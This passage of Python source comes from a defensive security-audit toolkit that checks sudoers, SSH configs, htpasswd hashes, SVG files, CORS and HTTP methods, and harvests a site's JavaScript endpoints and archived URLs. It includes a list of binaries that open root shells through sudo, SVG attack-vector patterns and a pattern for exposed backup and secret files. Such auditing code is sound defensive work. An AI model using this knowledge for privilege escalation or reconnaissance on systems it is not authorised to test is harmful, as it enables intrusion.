    return [(m.group(1), float(m.group(2)), m.group(3)) for m in re.finditer(r"^(\S+\.service)\s+([\d.]+)\s+(\w+)", raw, re.MULTILINE)]

@tool("service-hardening", "fortress", "Service sandboxing", "security",
      "How exposed each systemd service is (0 = locked down, 10 = full access), from systemd-analyze security, worst first",
      choice("scope", "Services", "system", "user"))
def service_hardening(scope):
    import shutil
    import subprocess

    if not shutil.which("systemd-analyze"):
        raise ToolError("This needs systemd (Linux)")
    raw = subprocess.run(["systemd-analyze", *(["--user"] if scope == "user" else []), "security", "--no-pager"],
                         capture_output=True, text=True, errors="replace", timeout=120, check=False).stdout
    units = _unit_scores(raw)
    if not units:
        raise ToolError("systemd-analyze security printed nothing")
    units.sort(key=lambda u: -u[1])
    count = Counter(u[2] for u in units)
    head = f"{len(units)} services · " + ", ".join(f"{count[k]} {k}" for k in ("UNSAFE", "EXPOSED", "MEDIUM", "OK", "SAFE") if count[k])
    out = head + "\n\n" + table([(n, f"{s:.1f}", p) for n, s, p in units[:30]], ("service", "exposure", "verdict"))
    return out + ("\n\nSee one in detail: systemd-analyze security <service>. Most UNSAFE entries are system daemons shipped that way;"
                  " your own units can add ProtectSystem=strict, PrivateTmp=yes, NoNewPrivileges=yes.")

WEAK_SSH = re.compile(r"cbc|arcfour|3des|blowfish|diffie-hellman-group1|diffie-hellman-group14-sha1|hmac-md5|hmac-sha1-96|\+ssh-rsa|\+ssh-dss", re.I)

@tool("ssh-client", "passport", "SSH client settings", "security", "Your ~/.ssh/config: hosts, agent and X11 forwarding, disabled host key checks, weak ciphers and key file permissions",
      text("data", "ssh config text (empty = read ~/.ssh/config)"))
def ssh_client(data):
    conf = Path.home() / ".ssh/config"
    if data.strip():
        src, conf = data, None
    elif conf.is_file():
        src = conf.read_text(errors="replace")
    else:
        raise ToolError("No ~/.ssh/config here: paste the file's text")
    hosts, rows, cur = [], [], None
    for n, raw in enumerate(src.splitlines(), 1):
        s = raw.split("#", 1)[0].strip()
        if not s:
            continue
        k, _, v = s.replace("=", " ", 1).partition(" ")
        k, v = k.lower(), v.strip().strip('"')
        if k in ("host", "match"):
            cur = {"host": v if k == "host" else f"match {v}", "hostname": "", "user": "", "port": "", "identity": ""}
            hosts.append(cur)
            continue
        name = cur["host"] if cur else "(all)"
        wide = name == "*" or name == "(all)"

        def add(level, what):
            rows.append((str(n), name, level, what))

        if k == "forwardagent" and v.lower() == "yes":
            add("high" if wide else "medium", "agent forwarding: root on that server can use your keys while you are logged in")
        elif k == "stricthostkeychecking" and v.lower() in ("no", "off"):
            add("high", "host key check off: a man in the middle is accepted silently (accept-new is the safe middle ground)")
        elif k in ("userknownhostsfile", "globalknownhostsfile") and v == "/dev/null":
            add("high", "known hosts thrown away: every connection trusts whatever key it sees")
        elif k == "forwardx11trusted" and v.lower() == "yes":
            add("medium", "trusted X11 forwarding: the server can read your keyboard and screen")
        elif k == "forwardx11" and v.lower() == "yes":
            add("low", "X11 forwarding on")
        elif k in ("ciphers", "kexalgorithms", "macs", "hostkeyalgorithms", "pubkeyacceptedalgorithms", "pubkeyacceptedkeytypes") and WEAK_SSH.search(v):
            add("medium", f"weak algorithm allowed in {k}: {', '.join(sorted(set(WEAK_SSH.findall(v))))}")
        elif k == "identityfile":
            if cur:
                cur["identity"] = v
            key = Path(v).expanduser()
            if os.name != "nt" and key.is_file() and key.stat().st_mode & 0o077:
                add("high", f"{v} can be read by other users (chmod 600)")
        if cur and k in ("hostname", "user", "port"):
            cur[k] = v
    if conf and os.name != "nt" and conf.stat().st_mode & 0o022:
        rows.append(("-", "-", "high", "~/.ssh/config can be changed by other users (chmod 600)"))
    out = f"{len(hosts)} host entries\n\n"
    if hosts:
        out += table([(h["host"], h["hostname"] or "-", h["user"] or "-", h["port"] or "22", h["identity"] or "-") for h in hosts[:40]],
                     ("host", "hostname", "user", "port", "key")) + "\n\n"
    return out + (table(rows, ("line", "host", "level", "finding")) if rows else "Nothing risky found")

def _ssh_blob_bits(blob: bytes) -> tuple[str, int]:
    import struct as st

    def field(o):
        n = st.unpack(">I", blob[o:o + 4])[0]
        return blob[o + 4:o + 4 + n], o + 4 + n

    kind, o = field(0)
    kind = kind.decode("ascii", "replace")
    if kind == "ssh-rsa":
        _, o = field(o)
        n, _ = field(o)
        return kind, int.from_bytes(n, "big").bit_length()
    if kind == "ssh-dss":
        p, _ = field(o)
        return kind, int.from_bytes(p, "big").bit_length()
    return kind, {"ssh-ed25519": 256, "ecdsa-sha2-nistp256": 256, "ecdsa-sha2-nistp384": 384, "ecdsa-sha2-nistp521": 521}.get(kind, 0)

@tool("known-hosts", "guestbook", "Known SSH hosts", "security", "Your ~/.ssh/known_hosts: every server key with its fingerprint, weak or short keys, hosts with conflicting keys, unhashed names",
      text("data", "known_hosts text (empty = read ~/.ssh/known_hosts)"))
def known_hosts(data):
    import hashlib

    if data.strip():
        src = data
    else:
        f = Path.home() / ".ssh/known_hosts"
        if not f.is_file():
            raise ToolError("No ~/.ssh/known_hosts here: paste the file's text")
        src = f.read_text(errors="replace")
    rows, seen, notes, plain, hashed = [], {}, [], 0, 0
    for n, raw in enumerate(src.splitlines(), 1):
        parts = raw.split()
        if not parts or parts[0].startswith("#"):
            continue
        marker = parts.pop(0) if parts[0].startswith("@") else ""
        if len(parts) < 3:
            notes.append(f"line {n}: not a known_hosts entry")
            continue
        hosts, ktype, b64 = parts[:3]
        try:
            blob = base64.b64decode(b64, validate=True)
            kind, bits = _ssh_blob_bits(blob)
        except (ValueError, IndexError):
            notes.append(f"line {n}: the key is not valid base64")
            continue
        fp = "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
        if hosts.startswith("|1|"):
            hashed += 1
            shown = "(hashed)"
        else:
            plain += 1
            shown = hosts[:40]
            for h in hosts.split(","):
                prev = seen.setdefault((h, kind), fp)
                if prev != fp:
                    notes.append(f"{h} has two different {kind} keys (line {n}): a reinstalled server, or someone in between. Check before connecting")
        risk = ("weak (DSA)" if kind == "ssh-dss" else f"short ({bits} bit)" if kind == "ssh-rsa" and bits < 2048
                else "revoked" if marker == "@revoked" else "CA" if marker == "@cert-authority" else "")
        rows.append((str(n), shown, kind.replace("ecdsa-sha2-", "ecdsa-"), str(bits or "?"), fp, risk))
    if not rows:
        raise ToolError("No host keys found")
    out = f"{len(rows)} keys: {plain} with readable host names, {hashed} hashed\n\n" + table(rows[:60], ("line", "host", "type", "bits", "fingerprint", "note"))
    if len(rows) > 60:
        out += f"\n… {len(rows) - 60} more"
    if plain:
        notes.append("readable host names list every server you use to anyone who reads this file (HashKnownHosts yes, then ssh-keygen -H)")
    return out + ("\n\n" + "\n".join(f"! {x}" for x in notes) if notes else "")

def _htpasswd_kind(h: str) -> tuple[str, str]:
    m = re.match(r"\$2[abxy]?\$(\d\d)\$", h)
    if m:
        return f"bcrypt cost {int(m.group(1))}", "ok" if int(m.group(1)) >= 10 else "weak: raise the cost to 10 or more"
    if h.startswith("$argon2"):
        return "Argon2", "ok"
    if h.startswith(("$5$", "$6$")):
        return ("SHA-256" if h[1] == "5" else "SHA-512") + "-crypt", "ok (bcrypt or Argon2 are slower for attackers)"
    if h.startswith("$apr1$"):
        return "Apache MD5 (apr1)", "weak: fast to crack, use htpasswd -B"
    if h.startswith("$1$"):
        return "MD5-crypt", "weak: fast to crack, use htpasswd -B"
    if h.startswith("{SHA}"):
        return "SHA-1, no salt", "weak: same password = same hash, use htpasswd -B"
    if h.startswith("{SSHA}"):
        return "salted SHA-1", "weak: fast to crack, use htpasswd -B"
    if re.fullmatch(r"[./0-9A-Za-z]{13}", h):
        return "DES crypt", "very weak: only the first 8 characters count"
    return "plain text?", "danger: the password itself seems to be stored"

@tool("htpasswd", "turnstile", "htpasswd audit", "security", "Which hash each user in an .htpasswd file uses (bcrypt, apr1, SHA, DES, plain text) and which ones to redo",
      text("data", "htpasswd text, or the path of the file"))
def htpasswd_audit(data):
    src, f = required(data, "htpasswd"), None
    one = src.strip()
    if "\n" not in one and len(one) < 4096 and Path(one).expanduser().is_file():
        f = Path(one).expanduser()
        src = f.read_text(errors="replace")
    rows, users, notes = [], Counter(), []
    for n, ln in enumerate(src.splitlines(), 1):
        ln = ln.strip()
        if not ln or ln.startswith("#"):
            continue
        user, sep, h = ln.partition(":")
        if not sep or not user:
            notes.append(f"line {n}: not user:hash")
            continue
        users[user] += 1
        kind, verdict = _htpasswd_kind(h.split(":", 1)[0])
        rows.append((str(n), user, kind, verdict))
    if not rows:
        raise ToolError("No user:hash lines found")
    notes += [f"{u} is listed {c} times: only the first line counts" for u, c in users.items() if c > 1]
    if f and os.name != "nt" and f.stat().st_mode & 0o004:
        notes.append(f"{f.name} is readable by every user on this machine (chmod 640, group of the web server)")
    bad = sum(1 for r in rows if not r[3].startswith("ok"))
    out = f"{len(rows)} users, {bad} to redo\n\n" + table(rows, ("line", "user", "hash", "verdict"))
    return out + ("\n\n" + "\n".join(f"! {x}" for x in notes) if notes else "")

def _known_keys(src: str, host: str, port: int) -> dict[str, str]:
    import hashlib
    import hmac

    name = host if port == 22 else f"[{host}]:{port}"
    found = {}
    for ln in src.splitlines():
        parts = ln.split()
        if len(parts) < 3 or parts[0].startswith("#"):
            continue
        if parts[0].startswith("@"):
            if parts[0] == "@revoked":
                continue
            parts = parts[1:]
        hosts, ktype, b64 = parts[:3]
        hit = False
        if hosts.startswith("|1|"):
            try:
                _, _, salt, h = hosts.split("|", 3)
                hit = hmac.compare_digest(hmac.new(base64.b64decode(salt), name.encode(), hashlib.sha1).digest(), base64.b64decode(h))
            except (ValueError, TypeError):
                continue
        else:
            hit = name in hosts.split(",")
        if hit:
            try:
                blob = base64.b64decode(b64)
                found[_ssh_blob_bits(blob)[0]] = "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
            except (ValueError, IndexError):
                continue
    return found

def _fingerprint_hosts(src: str) -> dict[str, list[str]]:
    import hashlib

    out: dict[str, list[str]] = {}
    for ln in src.splitlines():
        parts = ln.split()
        if len(parts) < 3 or parts[0].startswith(("#", "@")):
            continue
        try:
            fp = "SHA256:" + base64.b64encode(hashlib.sha256(base64.b64decode(parts[2])).digest()).decode().rstrip("=")
        except ValueError:
            continue
        out.setdefault(fp, []).extend(["(hashed name)"] if parts[0].startswith("|1|") else parts[0].split(","))
    return out

@tool("ssh-hostkey", "doorbell", "SSH host key check", "security", "Fetch a server's SSH host keys with ssh-keyscan and compare them with your known_hosts: same, new or CHANGED",
      line("target", "Host or IP (host:port for another port)"), network=True)
def ssh_hostkey(target):
    import hashlib

    host, port = _host_port(target, 22)
    out = call("ssh-keyscan", ["-T", "8", "-p", str(port), "--", host], timeout=40, ok_codes=(0, 1))
    keys = []
    for ln in out.splitlines():
        parts = ln.split()
        if len(parts) >= 3 and not ln.startswith("#"):
            try:
                blob = base64.b64decode(parts[2])
                kind, bits = _ssh_blob_bits(blob)
            except (ValueError, IndexError):
                continue
            keys.append((kind, bits, "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")))
    if not keys:
        raise ToolError(f"No SSH answer from {host}:{port} (closed port, firewall or not an SSH server)")
    kh = Path.home() / ".ssh/known_hosts"
    known = _known_keys(kh.read_text(errors="replace"), host, port) if kh.is_file() else {}
    rows, changed, known_elsewhere = [], False, False
    for kind, bits, fp in sorted(set(keys)):
        if kind not in known:
            other = _fingerprint_hosts(kh.read_text(errors="replace")).get(fp, []) if kh.is_file() else []
            state = f"known as {', '.join(other[:3])}" if other else "new (not in known_hosts)"
            known_elsewhere = known_elsewhere or bool(other)
        elif known[kind] == fp:
            state = "same as known_hosts"
        else:
            state, changed = "CHANGED", True
        rows.append((kind.replace("ecdsa-sha2-", "ecdsa-"), str(bits), fp, state))
    res = f"{host}:{port}\n\n" + table(rows, ("type", "bits", "fingerprint", "known_hosts"))
    if changed:
        res += ("\n\n! A key differs from the one you saved. If the server was not reinstalled, someone may be in between: do not log in. "
                f"If it was: ssh-keygen -R {host if port == 22 else f'[{host}]:{port}'}")
    elif not known and not known_elsewhere:
        res += "\n\nNot in known_hosts yet: compare the fingerprint with the server's console (ssh-keygen -lf /etc/ssh/ssh_host_ed25519_key.pub) before the first login."
    return res

SHELL_ESCAPE = {"vi", "vim", "nvim", "nano", "less", "more", "man", "find", "awk", "gawk", "python", "python3", "perl", "ruby", "lua", "bash", "sh",
                "zsh", "env", "tar", "zip", "git", "ftp", "ssh", "scp", "rsync", "nmap", "tee", "cp", "mv", "chmod", "chown", "dd", "systemctl",
                "journalctl", "docker", "podman", "node", "php", "tcpdump", "apt", "apt-get", "pacman", "dnf", "pip", "make", "ed", "sed", "crontab"}

@tool("sudoers", "warden", "sudo rules audit", "security", "Who may run what as root in sudoers: NOPASSWD, ALL, commands that open a shell, wildcards, LD_PRELOAD and other risky defaults",
      text("data", "sudoers text (empty = read /etc/sudoers and sudoers.d, needs root)"))
def sudoers(data):
    if data.strip():
        files = [("pasted", data)]
    else:
        root = Path("/etc/sudoers")
        try:
            files = [(str(f), f.read_text(errors="replace")) for f in [root, *sorted(Path("/etc/sudoers.d").glob("*"))] if f.is_file()]
        except PermissionError:
            raise ToolError("Only root can read /etc/sudoers: run `sudo cat /etc/sudoers /etc/sudoers.d/*` and paste the text") from None
    rows, notes = [], []
    for name, src in files:
        lines, buf = [], ""
        for n, raw in enumerate(src.splitlines(), 1):
            s = raw.split("#", 1)[0].rstrip() if not raw.lstrip().startswith("#include") else raw.strip()
            if s.endswith("\\"):
                buf += s[:-1] + " "
                continue
            if (buf + s).strip():
                lines.append((n, (buf + s).strip()))
            buf = ""
        for n, s in lines:
            where = f"{Path(name).name}:{n}"
            if s.startswith("Defaults"):
                m = re.search(r"env_keep\s*\+?=.*\b(LD_PRELOAD|LD_LIBRARY_PATH|PYTHONPATH|PERL5LIB)", s)
                if m:
                    rows.append((where, "-", "high", f"env_keep passes {m.group(1)}: any allowed command can load your code as root"))
                if "!authenticate" in s:
                    rows.append((where, "-", "high", "!authenticate: sudo never asks for a password"))
                if re.search(r"!env_reset|!use_pty", s):
                    rows.append((where, "-", "low", f"{re.search(r'!\w+', s).group(0)}: weaker isolation of sudo sessions"))
                if re.search(r"timestamp_timeout\s*=\s*-1", s):
                    rows.append((where, "-", "medium", "timestamp_timeout=-1: one password unlocks sudo until reboot"))
                continue
            if s.startswith(("#include", "@include", "Cmnd_Alias", "User_Alias", "Host_Alias", "Runas_Alias")):
                continue
            m = re.match(r"(\S+)\s+\S+\s*=\s*(?:\(([^)]*)\))?\s*(.*)", s)
            if not m:
                continue
            who, runas, cmds = m.group(1), m.group(2) or "root", m.group(3)
            nopw = "NOPASSWD:" in cmds
            cmds = re.sub(r"\b(NOPASSWD|PASSWD|SETENV|NOEXEC|EXEC|NOSETENV|LOG_INPUT|LOG_OUTPUT):", "", cmds).strip()
            items = [c.strip() for c in cmds.split(",") if c.strip()]
            if "ALL" in items:
                rows.append((where, who, "high" if nopw else "info", f"may run everything as {runas}" + (" WITHOUT a password" if nopw else " (with password)")))
                continue
            for c in items:
                prog = c.split()[0].rsplit("/", 1)[-1] if c.split() else ""
                if prog in SHELL_ESCAPE:
                    rows.append((where, who, "high" if nopw else "medium", f"{c[:50]}: {prog} can open a root shell, so this is the same as ALL"))
                elif "*" in c:
                    rows.append((where, who, "medium", f"{c[:50]}: wildcard lets extra arguments or paths through"))
                elif not c.startswith("/") and not c.startswith("!") and not re.fullmatch(r"[A-Z_][A-Z0-9_]*", c):
                    rows.append((where, who, "medium", f"{c[:50]}: not a full path, the command can be swapped via PATH"))
    if not rows:
        return f"{len(files)} file{'s' * (len(files) != 1)}, nothing risky found"
    order = {"high": 0, "medium": 1, "low": 2, "info": 3}
    rows.sort(key=lambda r: order[r[2]])
    return f"{len(files)} file{'s' * (len(files) != 1)}\n\n" + table(rows, ("where", "who", "level", "finding"))

SVG_RULES = [
    (re.compile(r"<script\b", re.I), "high", "<script> runs when the SVG is opened directly or inlined"),
    (re.compile(r"\son[a-z]+\s*=", re.I), "high", "event handler attribute (onload, onclick…) runs script"),
    (re.compile(r"(?:href|src|values|to|from)\s*=\s*[\"']?\s*(?:javascript|vbscript):", re.I), "high", "javascript: link"),
    (re.compile(r"data:text/html|data:image/svg\+xml", re.I), "high", "embedded HTML or SVG document in a data: URI"),
    (re.compile(r"<!ENTITY", re.I), "high", "XML entity: can read local files (XXE) or blow up memory in some parsers"),
    (re.compile(r"<foreignObject\b", re.I), "medium", "<foreignObject> embeds HTML inside the image"),
    (re.compile(r"<(?:iframe|embed|object)\b", re.I), "medium", "embedded frame or plugin"),
    (re.compile(r"<\?xml-stylesheet", re.I), "medium", "external stylesheet processing instruction"),
    (re.compile(r"(?:href|src)\s*=\s*[\"']\s*(?:https?:)?//", re.I), "medium", "loads a remote resource (tracking pixel or swap-out)"),
    (re.compile(r"@import|url\(\s*[\"']?\s*(?:https?:)?//", re.I), "medium", "CSS loads a remote resource"),
    (re.compile(r"<!DOCTYPE", re.I), "info", "DOCTYPE declaration"),
    (re.compile(r"<set\b|<animate\b[^>]*attributeName\s*=\s*[\"']?(?:href|xlink:href)", re.I), "medium", "animation that rewrites a link target"),
]

def _svg_findings(src: str) -> list[tuple[str, str, str, str]]:
    found = []
    for n, ln in enumerate(src.splitlines(), 1):
        for rx, level, why in SVG_RULES:
            m = rx.search(ln)
            if m:
                snip = ln[max(m.start() - 10, 0):m.end() + 30].strip()
                found.append((level, str(n), why, snip[:60]))
    order = {"high": 0, "medium": 1, "info": 2}
    return sorted(found, key=lambda r: (order[r[0]], int(r[1])))

@tool("svg-audit", "veneer", "SVG audit", "security", "Find what makes an SVG unsafe to upload or inline: scripts, event handlers, javascript: links, XML entities, foreignObject and remote loads",
      text("data", "SVG text, or the path of the file"))
def svg_audit(data):
    src = required(data, "SVG")
    one = src.strip()
    if "\n" not in one and len(one) < 4096 and Path(one).expanduser().is_file():
        p = Path(one).expanduser()
        if p.stat().st_size > 20_000_000:
            raise ToolError("File too large (limit 20 MB)")
        src = p.read_text(errors="replace")
    if not re.search(r"<svg\b", src, re.I):
        raise ToolError("No <svg> element found")
    rows = _svg_findings(src)
    if not rows:
        return "Nothing risky: no scripts, handlers, entities, embedded documents or remote loads"
    high = sum(r[0] == "high" for r in rows)
    head = f"{len(rows)} findings, {high} high" + (": do not serve this file as image/svg+xml or inline it without sanitising" if high else "")
    return head + "\n\n" + table(rows, ("level", "line", "why", "text"))

@tool("password-reuse", "echoes", "Password reuse in an export", "security",
      "Which passwords repeat across sites in a password manager CSV export (Bitwarden, Firefox, Chrome, KeePassXC). Nothing is saved",
      path("export", "Exported CSV file"))
def password_reuse(export):
    p = file(export, 50_000_000)
    rows = list(csv.reader(p.read_text(encoding="utf-8-sig", errors="replace").splitlines()))
    if len(rows) < 2:
        raise ToolError("The file has no rows")
    head = [h.strip().lower() for h in rows[0]]

    def col(*names):
        return next((i for i, h in enumerate(head) if h in names), None)

    pw = col("password", "login_password")
    site = col("url", "login_uri", "website", "origin_url", "name", "title")
    user = col("username", "login_username", "user name", "email")
    if pw is None:
        raise ToolError("No password column. Export as CSV from your password manager; the first row must name the columns")
    groups, total, weak = {}, 0, 0
    for r in rows[1:]:
        if len(r) <= pw or not r[pw]:
            continue
        total += 1
        weak += len(r[pw]) < 10
        label = (r[site] if site is not None and site < len(r) else "?") or "?"
        who = r[user] if user is not None and user < len(r) else ""
        groups.setdefault(r[pw], []).append(f"{label}" + (f" ({who})" if who else ""))
    reused = sorted((v for v in groups.values() if len(v) > 1), key=len, reverse=True)
    out = table([("passwords", total), ("distinct", len(groups)), ("accounts with one under 10 chars", weak),
                 ("reused groups", len(reused)), ("accounts sharing a password", sum(map(len, reused)))])
    for i, sites in enumerate(reused[:50], 1):
        out += f"\n\nGroup {i}: same password on {len(sites)} accounts\n  " + "\n  ".join(sites[:30])
    return out + ("" if reused else "\n\nEvery password is unique.")

@tool("cpu-vulnerabilities", "fissures", "CPU vulnerabilities", "security", "Spectre, Meltdown, MDS, Retbleed and the rest: what the kernel says about this processor, mitigations, SMT and microcode")
def cpu_vulnerabilities():
    base = Path("/sys/devices/system/cpu/vulnerabilities")
    if not base.is_dir():
        raise ToolError("Only readable on Linux (/sys/devices/system/cpu/vulnerabilities)")
    rows, bad = [], []
    for f in sorted(base.iterdir()):
        try:
            v = f.read_text().strip()
        except OSError:
            continue
        verdict = "ok" if v.startswith("Not affected") else "VULNERABLE" if v.startswith("Vulnerable") else "mitigated" if v.startswith("Mitigation") else "?"
        if verdict == "VULNERABLE":
            bad.append(f.name)
        rows.append((f.name, verdict, v[:90]))
    info = Path("/proc/cpuinfo").read_text(errors="replace") if Path("/proc/cpuinfo").exists() else ""
    model = re.search(r"^model name\s*:\s*(.+)$", info, re.M)
    micro = re.search(r"^microcode\s*:\s*(\S+)$", info, re.M)
    smt = Path("/sys/devices/system/cpu/smt/control")
    cmd = Path("/proc/cmdline").read_text() if Path("/proc/cmdline").exists() else ""
    off = re.findall(r"\b(mitigations=off|nospectre_v[12]|spectre_v2=off|nopti|mds=off|tsx=on)\b", cmd)
    out = table([("processor", model.group(1) if model else "?"), ("microcode", micro.group(1) if micro else "?"),
                 ("SMT / hyper-threading", smt.read_text().strip() if smt.exists() else "?"),
                 ("mitigations turned off on the kernel command line", ", ".join(off) or "none"), ("vulnerable", len(bad))])
    out += "\n\n" + table(rows, ("issue", "state", "kernel says"))
    if bad:
        out += "\n\nVulnerable: " + ", ".join(bad) + ". Update the kernel and the microcode package (intel-ucode / amd-ucode), then reboot."
    if "SMT vulnerable" in " ".join(r[2] for r in rows):
        out += "\nSome issues stay open while SMT is on; turning it off (nosmt) closes them at a speed cost."
    return out

def _req(url: str, method: str = "GET", headers: dict | None = None, max_bytes: int = 2_000_000, timeout: int = 10):
    req = urllib.request.Request(url, method=method, headers={"User-Agent": UA, **(headers or {})})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.headers, r.read(max_bytes)
    except urllib.error.HTTPError as e:
        return e.code, e.headers, e.read(max_bytes)
    except (urllib.error.URLError, TimeoutError, OSError) as e:
        raise ToolError(f"Unreachable: {url} ({getattr(e, 'reason', e)})") from None

@tool("cors", "crossing", "CORS check", "security", "Whether other websites can read your site's or API's responses: reflected and null origins, wildcards, loose prefix and suffix matching",
      line("url", "Website or API URL"), choice(*PERMISSION), network=True)
def cors(url, allowed):
    _allowed(allowed)
    u = _url(url)
    host = urlsplit(u).hostname
    probes = [("other site", "https://ego-cors-probe.example", "foreign"), ("null origin", "null", "foreign"),
              ("suffix trick", f"https://{host}.ego-cors-probe.example", "foreign"), ("prefix trick", f"https://ego{host}", "foreign"),
              ("subdomain", f"https://ego-probe.{host}", "sub"), ("plain http", f"http://{host}", "http")]
    rows, issues = [], []
    for name, origin, kind in probes:
        st, h, _ = _req(u, headers={"Origin": origin}, max_bytes=0)
        acao, creds = h.get("Access-Control-Allow-Origin", ""), h.get("Access-Control-Allow-Credentials", "").lower() == "true"
        if acao == "*":
            verdict = "wildcard: public data only, browsers drop cookies"
        elif acao == origin:
            verdict = {"foreign": "✗ reflected" if creds else "! reflected", "sub": "! trusts subdomains", "http": "! trusts plain http"}[kind]
            if kind == "foreign":
                issues.append(f"{verdict} {name} ({origin})" + (": with credentials, any website can read a logged-in user's data" if creds else
                                                                ": any website can read these responses"))
            elif creds:
                issues.append(f"{verdict} with credentials: " + ("an XSS on any subdomain can read logged-in data" if kind == "sub" else
                                                                "an attacker on the network can inject an http page that reads logged-in data"))
            if "origin" not in h.get("Vary", "").lower():
                issues.append(f"! {name}: the origin is echoed without Vary: Origin, so a cache can serve one origin's answer to another")
        else:
            verdict = "not allowed" if not acao else f"fixed: {acao}"
        rows.append((name, st, acao or "—", "yes" if creds else "no", verdict))
    head = table(rows, ("probe", "status", "allow-origin", "credentials", "result"))
    return f"{u}\n\n{head}\n\n" + ("\n".join(dict.fromkeys(issues)) if issues else "✓ No other website is allowed to read these responses")

RISKY_METHODS = {"PUT", "DELETE", "PATCH", "PROPFIND", "PROPPATCH", "MKCOL", "COPY", "MOVE", "LOCK", "UNLOCK", "CONNECT", "TRACE", "TRACK", "DEBUG"}

@tool("http-methods", "gavel", "HTTP methods", "security", "Which HTTP methods a server allows: the OPTIONS list, TRACE echo, WebDAV and a made-up method; sends nothing that changes data",
      line("url", "Website or API URL"), choice(*PERMISSION), network=True)
def http_methods(url, allowed):
    _allowed(allowed)
    u = _url(url)
    rows, issues = [], []
    st, h, _ = _req(u, "OPTIONS", max_bytes=0)
    allow = h.get("Allow") or h.get("Access-Control-Allow-Methods") or ""
    rows.append(("OPTIONS", st, allow or "no Allow header"))
    st, _, body = _req(u, "TRACE", headers={"X-Ego-Probe": "ego-trace-probe"}, max_bytes=65536)
    echoed = 200 <= st < 300 and b"ego-trace-probe" in body
    rows.append(("TRACE", st, "echoes the request back" if echoed else ""))
    if echoed:
        issues.append("✗ TRACE echoes requests, headers included: turn it off (TraceEnable Off in Apache)")
    st, _, _ = _req(u, "HEAD", max_bytes=0)
    rows.append(("HEAD", st, ""))
    st, _, _ = _req(u, "EGOPROBE", max_bytes=0)
    rows.append(("EGOPROBE (made up)", st, "answered like a normal request" if 200 <= st < 300 else ""))
    if 200 <= st < 300:
        issues.append("! A made-up method is answered like GET: access rules that only list some methods can be bypassed")
    risky = sorted({m for m in re.split(r"[,\s]+", allow.upper()) if m in RISKY_METHODS})
    if risky:
        dav = " (WebDAV is on)" if {"PROPFIND", "MKCOL"} & set(risky) else ""
        issues.append(f"! OPTIONS lists {', '.join(risky)}{dav}: make sure each one needs a login")
    return f"{u}\n\n" + table(rows, ("method", "status", "note")) + "\n\n" + ("\n".join(issues) or "✓ Only the usual methods")

STATIC_EXT = re.compile(r"\.(?:js|mjs|css|png|jpe?g|gif|svg|webp|ico|woff2?|ttf|eot|map|mp4|webm|mp3)$", re.I)

@tool("js-endpoints", "cartographer", "JavaScript endpoints", "security", "API paths, outside services and secret-looking keys inside a website's own JavaScript",
      line("url", "Website"), choice(*PERMISSION), network=True)
def js_endpoints(url, allowed):
    _allowed(allowed)
    u = _url(url)
    host = urlsplit(u).hostname
    _, _, body = _req(u)
    page = body.decode(errors="replace")
    srcs = [urljoin(u, s) for s in re.findall(r"""<script[^>]+src\s*=\s*["']([^"']+)""", page, re.I)]
    own = [s for s in dict.fromkeys(srcs) if urlsplit(s).hostname == host][:25]
    texts = [("inline", "\n".join(re.findall(r"<script[^>]*>(.*?)</script>", page, re.S | re.I)))]
    for s in own:
        try:
            texts.append((urlsplit(s).path, _req(s, max_bytes=5_000_000)[2].decode(errors="replace")))
        except ToolError:
            continue
    paths, hosts, secrets = Counter(), Counter(), []
    for name, t in texts:
        for m in re.finditer(r"""["'`](/[A-Za-z0-9_\-]+(?:/[A-Za-z0-9_\-.{}:$]+)+/?)(?:\?[^"'`\s]*)?["'`]""", t):
            if not STATIC_EXT.search(m[1]):
                paths[m[1][:120]] += 1
        for m in re.finditer(r"""["'`]((?:https?|wss?)://[A-Za-z0-9.-]+)[^"'`\s]{0,200}["'`]""", t):
            h = urlsplit(m[1]).hostname or ""
            if h and h != host and not h.endswith(("w3.org", "example.com")):
                hosts[h] += 1
        secrets += [(label, name, m[0][:8] + "…") for rx, label in SECRETS for m in rx.finditer(t)]
    out = [f"{u}: read {len(texts) - 1} own script file{'s' * (len(texts) != 2)} and the inline scripts"]
    if paths:
        out.append(f"{len(paths)} paths\n" + "\n".join(f"  {p}" for p in sorted(paths)[:120]))
    if hosts:
        out.append("Outside services\n" + table([(h, n) for h, n in hosts.most_common(30)], ("host", "mentions")))
    if secrets:
        out.append("✗ Secret-looking values (only the start is shown)\n" + table(secrets[:30], ("kind", "file", "starts with")))
    if len(out) == 1:
        out.append("No paths, outside services or keys found (the site may build its scripts at runtime)")
    return "\n\n".join(out)

JUICY = re.compile(r"\.(?:bak|old|orig|swp|sql|db|sqlite|zip|tar|t?gz|7z|rar|env|log|conf|cfg|ini|ya?ml|pem|key|p12|pfx|csv|xlsx?|docx?|pdf)(?:$|\?)|"
                   r"/(?:\.git|\.env|wp-config|phpinfo|server-status|backup|dump|admin|debug|swagger|graphql|actuator)", re.I)

@tool("wayback-urls", "fossils", "Archived URLs", "security", "Every address of a domain the Internet Archive has seen: forgotten files, parameters and subdomains, without touching the site",
      line("domain", "Domain"), choice("subdomains", "Subdomains", "include", "only this host"), choice(*PERMISSION), network=True)
def wayback_urls(domain, subdomains, allowed):
    _allowed(allowed)
    d = _domain(domain)
    pattern = f"*.{d}/*" if subdomains == "include" else f"{d}/*"
    q = urllib.parse.urlencode({"url": pattern, "output": "json", "fl": "original,statuscode", "collapse": "urlkey", "limit": "20000"})
    st, _, body = _req(f"https://web.archive.org/cdx/search/cdx?{q}", max_bytes=40_000_000, timeout=90)
    if st != 200:
        raise ToolError(f"The Internet Archive answered {st}: try again in a minute")
    try:
        rows = json.loads(body or b"[]")[1:]
    except json.JSONDecodeError:
        raise ToolError("The Internet Archive sent an unreadable answer (the list may be too long): try 'only this host'") from None
    if not rows:
        return f"The Internet Archive has no addresses under {d}"
    urls = list(dict.fromkeys(r[0] for r in rows))
    subs, params = Counter(), Counter()
    for x in urls:
        sp = urlsplit(x)
        subs[(sp.hostname or "").lower()] += 1
        for k, _ in urllib.parse.parse_qsl(sp.query, keep_blank_values=True):
            params[k] += 1
    juicy = sorted({x for x in urls if JUICY.search(urlsplit(x).path + ("?" if urlsplit(x).query else ""))})
    out = [f"{len(urls)} archived addresses under {d}"]
    if len(subs) > 1:
        out.append("Hosts\n" + table(subs.most_common(30), ("host", "addresses")))
    if params:
        out.append("Parameters (test these for injection on your own site)\n" + ", ".join(f"{k} ({n})" for k, n in params.most_common(40)))
